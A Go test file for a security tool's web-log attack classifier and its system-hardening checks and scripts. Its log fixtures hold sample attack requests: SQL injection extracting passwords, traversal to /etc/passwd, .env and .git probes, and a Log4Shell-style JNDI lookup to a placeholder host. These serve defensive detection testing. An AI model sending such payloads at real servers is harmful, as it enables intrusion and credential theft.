package security

import (
	"os/exec"
	"strings"
	"testing"
)

func TestParseWebLogClassifiesAndGroups(t *testing.T) {
	output := strings.Join([]string{
		"@F\t/var/log/nginx/access.log",
		`203.0.113.9 - - [14/Oct/2026:10:00:01 +0800] "GET /index.php?id=1%20UNION%20SELECT%20user,password%20FROM%20users HTTP/1.1" 200 512 "-" "sqlmap/1.7"`,
		`203.0.113.9 - - [14/Oct/2026:10:00:02 +0800] "GET /../../etc/passwd HTTP/1.1" 400 0 "-" "sqlmap/1.7"`,
		`198.51.100.4 - - [14/Oct/2026:10:01:00 +0800] "GET /.env HTTP/1.1" 404 0 "-" "Mozilla/5.0"`,
		`198.51.100.4 - - [14/Oct/2026:10:01:01 +0800] "GET /.git/config HTTP/1.1" 404 0 "-" "Mozilla/5.0"`,
		`192.0.2.7 - - [14/Oct/2026:10:02:00 +0800] "GET /?x=${jndi:ldap://192.0.2.7/a} HTTP/1.1" 200 10 "-" "curl/8.0"`,
		`192.0.2.8 - - [14/Oct/2026:10:03:00 +0800] "GET /products?sort=select-option HTTP/1.1" 200 10 "-" "Mozilla/5.0"`,
		`192.0.2.9 - - [14/Oct/2026:10:03:00 +0800] "GET /download HTTP/1.1" 200 10 "-" "curl/8.0"`,
		"__END__",
	}, "\n")
	report, ok := parseWebLog(output)
	if !ok || len(report.Logs) != 1 || report.Requests != 5 || len(report.Attackers) != 3 {
		t.Fatalf("report=%+v", report)
	}
	byIP := map[string]WebAttacker{}
	for _, attacker := range report.Attackers {
		byIP[attacker.IP] = attacker
	}
	sqlmap := byIP["203.0.113.9"]
	if sqlmap.Categories["sqli"] != 1 || sqlmap.Categories["traversal"] != 1 || sqlmap.Categories["scanner"] != 2 || sqlmap.Statuses["2xx"] != 1 || sqlmap.Statuses["4xx"] != 1 {
		t.Fatalf("sqlmap=%+v", sqlmap)
	}
	if byIP["198.51.100.4"].Categories["sensitive"] != 2 || byIP["192.0.2.7"].Categories["rce"] != 1 {
		t.Fatalf("attackers=%+v", byIP)
	}
	// Ordinary URLs containing "select" and plain curl are not attacks.
	if _, found := byIP["192.0.2.8"]; found {
		t.Fatal("false positive on a normal URL")
	}
	events := webLogEvents("h1", report)
	severity := map[string]Severity{}
	for _, event := range events {
		severity[event.SourceIP] = event.Severity
		if event.Evidence["method"] != "log" || !strings.Contains(event.Detail, "不代表攻击成功") {
			t.Fatalf("event=%+v", event)
		}
	}
	if severity["192.0.2.7"] != High || severity["203.0.113.9"] != Medium || severity["198.51.100.4"] != Low {
		t.Fatalf("severity=%v", severity)
	}
}

func TestHardeningEvaluateAndScripts(t *testing.T) {
	if bits, ok := modeBits("go-rwx"); !ok || bits != 0o077 {
		t.Fatalf("bits=%o", bits)
	}
	report := evaluateHardening(map[string]string{"net.ipv4.tcp_syncookies": "1", "kernel.randomize_va_space": "1"},
		map[string]string{"/etc/shadow": "644", "/etc/passwd": "644", "/etc/crontab": "600"})
	results := map[string]HardeningResult{}
	for _, item := range report.Items {
		results[item.ID] = item
	}
	if !results["sysctl.syncookies"].OK || results["sysctl.aslr"].OK || results["mode.shadow"].OK || !results["mode.passwd"].OK || !results["mode.crontab"].OK {
		t.Fatalf("results=%+v", results)
	}
	// Items the system does not have count as satisfied, not as failures.
	if !results["sysctl.hardlinks"].Missing || !results["sysctl.hardlinks"].OK {
		t.Fatalf("missing item=%+v", results["sysctl.hardlinks"])
	}
	changes := hardeningChanges(HardeningPolicy{Items: []string{"sysctl.aslr", "mode.shadow", "sysctl.syncookies"}}, report)
	if len(changes) != 2 {
		t.Fatalf("changes=%+v", changes)
	}
	if err := (HardeningPolicy{Items: []string{"sysctl.unknown"}}).Validate(); err == nil {
		t.Fatal("unknown item accepted")
	}
	items := []HardeningItem{}
	for _, id := range []string{"sysctl.aslr", "sysctl.syncookies", "mode.shadow", "mode.cron_d"} {
		item, _ := hardeningItem(id)
		items = append(items, item)
	}
	apply, err := hardeningApplyScript("hard-0123456789abcdef", items)
	if err != nil {
		t.Fatal(err)
	}
	rollback, _ := hardeningRollbackScript("hard-0123456789abcdef")
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	for name, script := range map[string]string{"apply": apply, "rollback": rollback, "weblog": weblogScriptText(), "resources": resourcesScript} {
		command := exec.Command(sh, "-n")
		command.Stdin = strings.NewReader(script)
		if output, err := command.CombinedOutput(); err != nil {
			t.Fatalf("%s: %v %s", name, err, output)
		}
	}
	for _, forbidden := range []string{"ip_forward", "rp_filter"} {
		if strings.Contains(apply, forbidden) {
			t.Fatalf("hardening must not touch %s", forbidden)
		}
	}
}
